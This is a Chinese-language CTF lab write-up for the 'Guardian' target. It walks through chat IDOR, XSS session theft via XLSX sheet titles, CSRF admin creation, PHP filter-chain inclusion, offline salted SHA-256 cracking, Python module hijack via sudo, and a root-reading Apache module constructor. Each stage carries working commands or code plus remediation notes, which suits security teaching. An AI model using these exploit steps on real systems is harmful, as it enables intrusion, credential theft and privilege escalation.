# Guardian — 完整题解

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 环境与目标

Guardian 是一套以大学门户为业务背景的 Linux Docker 靶机。目标容器承载公开站点、学生门户、Gitea 和 OpenSSH。玩家侧开放 HTTP/80 和 SSH/22；MySQL 与 Gitea 后端只在目标容器内部监听。开始时只需要将 `guardian.trytopwn.test` 映射到靶机 IP，不要预先添加尚未发现的内部主机名。

使用发放的学生账户进入门户。本文记录七个已经由独立非 root 玩家通过网络入口取得、并与版本 Manifest 逐一比对的阶段：私有会话记录、讲师会话、管理员操作、Web 服务身份、Jamil SSH、Mark 维护账户和目标容器 Root。完整七阶段连续攻击链、普通业务、讲师课程数据隔离与容器重启复验均在 CI #48360842517 通过。

### 初始入口与虚拟主机发现

先访问公开大学门户：

```bash
$ curl -i http://guardian.trytopwn.test/
```

从页面中的 Student Portal 链接发现 `portal.guardian.trytopwn.test`，再将该主机名映射到同一靶机 IP，进入学生门户。不要把它当成需要事先猜出的目标。

取得站内通信线索后，消息会说明员工使用 Gitea，但不会直接给出其主机名。根据这一服务线索，对同一目标进行 HTTP Host 虚拟主机枚举，识别 `gitea.guardian.trytopwn.test`，再按需添加映射。这样初始入口、门户发现和内部代码仓库发现是三个连续步骤，而不是在题目开始时一次性获得全部主机名。

<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN chat-id-or -->
## 阶段一：私有会话记录

### 从正常学生业务开始

登录后浏览课程、作业、个人资料和站内通信。消息页面通过联系人目录生成会话入口，链接将两个用户 ID 作为 `chat_users` 数组参数提交给服务端。

通讯录会列出联系人名称，并在每个 Open 链接的 `chat_users[1]` 参数中带出对应用户编号。找到 admin 与 Jamil Enockson 两个联系人，使用链接中的编号组合读取他们之间的会话；这两个编号分别为 1 和 2。当前学生并不是该会话的参与者。

保留登录 Cookie 后，尝试读取一组不包含当前学生 ID 的用户组合：

```bash
$ curl -sS -c cookies.txt -b cookies.txt \
  -d 'username=GU0142023&password=GU1234' \
  http://portal.guardian.trytopwn.test/login.php

$ curl -sS -b cookies.txt --get \
  --data-urlencode 'chat_users[0]=1' \
  --data-urlencode 'chat_users[1]=2' \
  http://portal.guardian.trytopwn.test/student/chat.php
```

响应包含用户 1 与用户 2 之间的历史消息，其中有内部迁移记录及一条员工 Gitea 凭据；私有会话记录中也包含本阶段的完整 Flag。独立玩家测试将响应中的值与 Manifest 的 `chat_idor` 项逐字比较，确认结果来自玩家可访问的业务页面，而不是直接读取数据库或容器文件。

### 漏洞根因与修复

问题不在 SQL 注入。服务端使用预处理语句绑定两个用户 ID，查询参数没有改变 SQL 语法；真正缺失的是对象级授权检查。

`labs/guardian/app/portal/student/chat.php` 从 `$_GET['chat_users']` 读取两个 ID，随后查询这两个用户之间的全部消息。查询只验证消息双方与客户端提交的 ID 匹配，却没有确认当前会话中的 `user_id` 是其中一方。攻击者因此可以把任意用户对作为查询对象，读取不属于自己的私有对话。

修复时应从服务端会话取得当前用户 ID，并将其作为授权条件的一部分。不要把客户端提交的双方 ID 当作授权证明。查询应显式约束当前用户必须是 sender 或 receiver，并验证联系人关系。预处理语句仍然需要保留，但它只解决 SQL 语法注入，不会自动解决 IDOR。
<!-- TTP-WRITEUP:STAGE:END chat-id-or -->

<!-- TTP-WRITEUP:STAGE:BEGIN lecturer-session -->
## 阶段二：讲师会话

学生可通过正常作业页面上传 XLSX。讲师预览提交时，应用使用真实 PhpSpreadsheet 3.7.0 HTML Writer 生成多工作表导航；工作表标题没有被正确转义。将脚本内容放入工作表标题并通过正常作业表单上传后，真实 Chromium 审阅进程会在讲师源站上下文中打开预览。

```bash
$ curl -sS -b student.cookies \
  -F 'csrf_token=<UPLOAD_CSRF_TOKEN>' \
  -F 'attachment=@review.xlsx;type=application/vnd.openxmlformats-officedocument.spreadsheetml.sheet' \
  'http://portal.guardian.trytopwn.test/student/submission.php?id=1'
```

预览中的脚本将讲师 PHP Session Cookie 发送到玩家控制的回连监听器。取得 `PHPSESSID` 后，将其用于讲师工作区：

```bash
$ curl -sS -H 'Cookie: PHPSESSID=<CAPTURED_SESSION_ID>' \
  http://portal.guardian.trytopwn.test/lecturer/index.php
```

工作区返回本阶段 Flag。独立玩家 E2E 将其与 Manifest 的 `lecturer_session` 项逐字比较。漏洞根因是旧版 HTML Writer 的不安全输出与高权限浏览器打开不可信预览的组合。修复应升级到已修复版本、对输出做上下文编码、为 Session Cookie 设置 `HttpOnly` / `SameSite` / `Secure`，并在隔离浏览器中审阅不可信文件。
<!-- TTP-WRITEUP:STAGE:END lecturer-session -->

<!-- TTP-WRITEUP:STAGE:BEGIN admin-csrf -->
## 阶段三：管理员操作

讲师工作区允许创建带参考链接的公告。使用上一阶段取得的讲师 Session，读取公告表单中的 CSRF Token；再使用 Chat IDOR 暴露的 Gitea 凭据，向公开参考资料仓库发布一个包含自动提交表单的 HTML 页面。表单目标是 Portal 的管理员用户创建路由，字段设置新账户的管理员角色。

```bash
$ curl -sS -u 'jamil.enockson:<GITEA_PASSWORD>' \
  -H 'Content-Type: application/json' -X POST \
  --data '{"message":"Publish reference","content":"<BASE64_HTML_FORM>","branch":"main"}' \
  'http://gitea.guardian.trytopwn.test/api/v1/repos/Guardian/guardian.trytopwn.test/contents/review.html'
```

通过讲师正常公告流程提交该参考链接。管理员的真实 Chromium 审阅进程访问同站 Gitea 页面后，自动表单向 Portal 提交管理员账户创建请求。使用新账户登录 `/admin/index.php`，再访问 `/admin/reports.php`，取得与 Manifest `admin_action` 完全一致的 Flag。

根因是高权限审阅器打开了不可信页面，且 CSRF Token 没有充分绑定当前会话和操作。修复应将 Token 绑定会话、操作和有效期，并在隔离浏览器中预览外部链接；禁止管理员浏览器自动访问用户提交的任意 URL。
<!-- TTP-WRITEUP:STAGE:END admin-csrf -->

<!-- TTP-WRITEUP:STAGE:BEGIN php-filter-chain -->
## 阶段四：Web 服务身份

管理员报告路由从 `report` 参数选择报告文件，参数没有被限制为固定报告 ID，最终进入 PHP include。运行时还启用了 `allow_url_include`。以管理员身份构造 PHP Filter Chain：先解码 `data://` 中的 Base64，再 include 解码后的 PHP 内容，读取 Web 服务账户可读的 Flag 文件。

```bash
$ php -r '$p="<?php echo file_get_contents(\"/var/lib/guardian/flags/web.txt\"); ?>"; echo "php://filter/convert.base64-decode/resource=data://text/plain,".base64_encode($p), PHP_EOL;'

$ curl -sS -G -b admin.cookies \
  --data-urlencode 'report=<GENERATED_PHP_FILTER_CHAIN>' \
  http://portal.guardian.trytopwn.test/admin/reports.php
```

响应返回 `/var/lib/guardian/flags/web.txt`。该文件授权给 `www-data` 读取，因此此阶段证明的是 Web 服务身份，而非 Root。修复应使用固定报告 ID 到服务端文件的映射，禁止把请求参数直接传给 include，并在生产环境关闭 `allow_url_include`。
<!-- TTP-WRITEUP:STAGE:END php-filter-chain -->

<!-- TTP-WRITEUP:STAGE:BEGIN ssh-user -->
## 阶段五：Jamil SSH 账户

### 从会话中取得 Gitea 访问凭据

前一阶段的私有对话还包含员工用于访问 Gitea 的凭据。使用该凭据访问私有仓库 `portal.guardian.trytopwn.test`。匿名请求无法读取该仓库；认证后的 Contents API 可以返回源文件。

```bash
$ curl -sS -u 'jamil.enockson:<GITEA_PASSWORD>' \
  http://gitea.guardian.trytopwn.test/api/v1/repos/Guardian/portal.guardian.trytopwn.test/contents/config/config.php \
  | jq -r '.content' | base64 -d
```

配置文件包含密码哈希使用的 salt。继续读取 `scripts/seed.php`，检查用户初始化逻辑，可以找到 Jamil 账户的固定哈希。该账户的哈希由 SHA-256 对候选口令与 salt 拼接后计算，因此可以离线验证字典候选值：

```python
import hashlib

salt = "<SOURCE_SALT>"
target = "<JAMIL_SHA256_HASH>"

for candidate in open("wordlist.txt", encoding="utf-8"):
    password = candidate.rstrip("\\n")
    if hashlib.sha256((password + salt).encode()).hexdigest() == target:
        print("match:", password)
        break
```

这里不需要对 SSH 服务进行在线爆破。源码泄露提供盐值与哈希，离线计算即可判断候选值是否匹配。独立玩家测试使用测试字典恢复凭据，并确认该凭据能够通过真实 OpenSSH 认证。

### 验证 SSH 身份并取得 User Flag

```bash
$ ssh jamil@guardian.trytopwn.test
jamil@guardian:~$ id -un
jamil
jamil@guardian:~$ cat /home/jamil/user.txt
TTP{<JAMIL_FLAG>}
```

验收端检查 SSH 命令返回码、登录后的用户名以及 `/home/jamil/user.txt` 的完整内容，并将 Flag 与 Manifest 的 `jamil` 项比较。仅证明 SSH 登录成功并不足以完成该阶段；必须从真实 SSH 会话中取得对应文件内容。

### 漏洞根因与修复

这一步由两个问题串联而成：前一阶段的 IDOR 暴露员工 Gitea 凭据；私有源代码仓库又保存了认证配置和账户哈希材料。私有仓库只能降低匿名访问风险，不能抵御已经被窃取的有效凭据。

Jamil 的口令哈希使用快速 SHA-256，不适合密码存储。攻击者可以在离线环境中高速计算候选值。密码应使用 Argon2id、scrypt 或经过适当成本配置的 bcrypt，并为每个账户生成独立随机 salt。应用密钥、服务凭据和密码材料不应随应用源代码存储；应使用受访问控制的 Secret 管理机制，并限制 Gitea 账户只读取完成工作所需的仓库与文件。对 SSH 账户还应使用独立强口令或密钥认证，并及时轮换因源代码泄露而暴露的凭据。
<!-- TTP-WRITEUP:STAGE:END ssh-user -->

<!-- TTP-WRITEUP:STAGE:BEGIN python-import -->
## 阶段六：Mark 维护账户

### 检查 Jamil 可执行的维护命令

登录为 Jamil 后，检查 sudo 允许执行的命令：

```bash
jamil@guardian:~$ sudo -l
( mark ) NOPASSWD: /opt/scripts/utilities/utilities.py
```

该规则允许 Jamil 以 Mark 身份运行固定的 Python 维护入口。还需要检查程序启动时加载的模块，以及这些模块是否由低权限用户控制。

`utilities.py` 在启动时执行：

```python
from utils import attachments, db, logs, status
```

其中 `utils.status` 在命令分派前就已经导入。目标初始化将 `/opt/scripts/utilities/utils/status.py` 设置为 `mark:admins`、权限模式 `0770`；Jamil 属于 `admins` 组，因此可以修改这个 Python 模块。与此同时，`utilities.py` 设置了 `sys.dont_write_bytecode = True`，使导入过程直接使用当前源文件，不会因旧的字节码缓存而掩盖修改。

### 利用可写模块跨越身份边界

在修改共享模块前先保存原文件。将 `status.py` 中的 `show_status()` 改为读取 Mark 有权访问的维护账户文件，然后调用原有 sudo 入口：

```python
def show_status():
    with open("/home/mark/mark.txt", "r", encoding="utf-8") as flag:
        print(flag.read().strip())
```

```bash
jamil@guardian:~$ sudo -n -u mark /opt/scripts/utilities/utilities.py system-status
TTP{<MARK_FLAG>}
```

命令仍然调用目标原有的 `utilities.py`，没有使用测试专用接口或容器内直读。执行时 Python 以 Mark 身份导入可写模块，模块代码因此获得 Mark 的文件访问权限。独立玩家 E2E 通过 SSH 修改模块并执行维护入口，取得的输出与 Manifest 的 `mark` 项一致。测试结束后应恢复原始模块并清除字节码缓存，避免修改影响后续运行。

### 漏洞根因与修复

sudoers 对可执行文件路径做限制，并不意味着该命令的整个执行依赖链都是可信的。这里的 `utilities.py` 本身由 root 管理，但它导入的 `utils.status` 可被 Jamil 修改。以 Mark 身份启动解释器后，攻击者控制的模块代码也随之以 Mark 身份执行。这属于可写 Python 导入依赖导致的权限提升，而不是 sudo 命令参数本身存在 shell 注入。

修复时应确保特权程序及其导入目录、模块文件均由可信管理员拥有，低权限组不可写；避免将用户可写目录放入特权 Python 进程的模块搜索路径。更稳妥的设计是把需要特权的操作拆成最小化、固定输入的独立服务，或使用严格校验的参数化 helper，而不是让低权限用户可修改的 Python 代码在更高权限下导入执行。sudoers 的命令白名单必须同时审查解释器、脚本、导入模块、配置文件和可执行依赖。
<!-- TTP-WRITEUP:STAGE:END python-import -->

<!-- TTP-WRITEUP:STAGE:BEGIN apache-root -->
## 阶段七：目标容器 Root

Mark 的 sudo 权限包含 root 身份运行 `/usr/local/bin/safeapache2ctl`。该工具是本 Lab 对目标专用程序行为的重建。其配置检查器对 `LoadModule` 行解析不完整，只要模块路径位于 `/home/mark/confs/` 就会接受；而该目录由 Mark 写入。

在 AttackBox 上编译一个真实 Apache 动态模块。模块 constructor 在 Apache 加载时运行，读取 `/root/root.txt` 并把内容写入 Mark 可访问的目录：

```c
#include <fcntl.h>
#include <unistd.h>
#include <httpd.h>
#include <http_config.h>
__attribute__((constructor)) static void module_init(void) {
    char flag[256] = {0};
    int in = open("/root/root.txt", O_RDONLY);
    if (in < 0) return;
    ssize_t n = read(in, flag, sizeof(flag)-1);
    close(in);
    if (n <= 0) return;
    int out = open("/home/mark/confs/root-flag.txt", O_WRONLY|O_CREAT|O_TRUNC, 0644);
    if (out >= 0) { write(out, flag, (size_t)n); close(out); }
}
```

```bash
$ gcc -shared -fPIC -I/usr/include/apache2 -I/usr/include/apr-1.0 -o guardian-module.so guardian-module.c
$ scp guardian-module.so guardian.conf jamil@guardian.trytopwn.test:/tmp/
```

通过 Jamil 可写的 Python 模块边界，以 Mark 身份将模块和配置放入 `/home/mark/confs/`，再调用维护入口。root 身份的 Apache 加载模块时，constructor 在目标容器 UID 0 上下文中执行，随后从维护工具输出中取得 Root Flag。该 Root 只代表目标容器 UID 0，不涉及宿主机或容器逃逸。修复应确保模块和配置目录由 root 拥有且不可被低权限用户写入，并使用可靠的 Apache 配置解析和严格模块 allowlist。
<!-- TTP-WRITEUP:STAGE:END apache-root -->
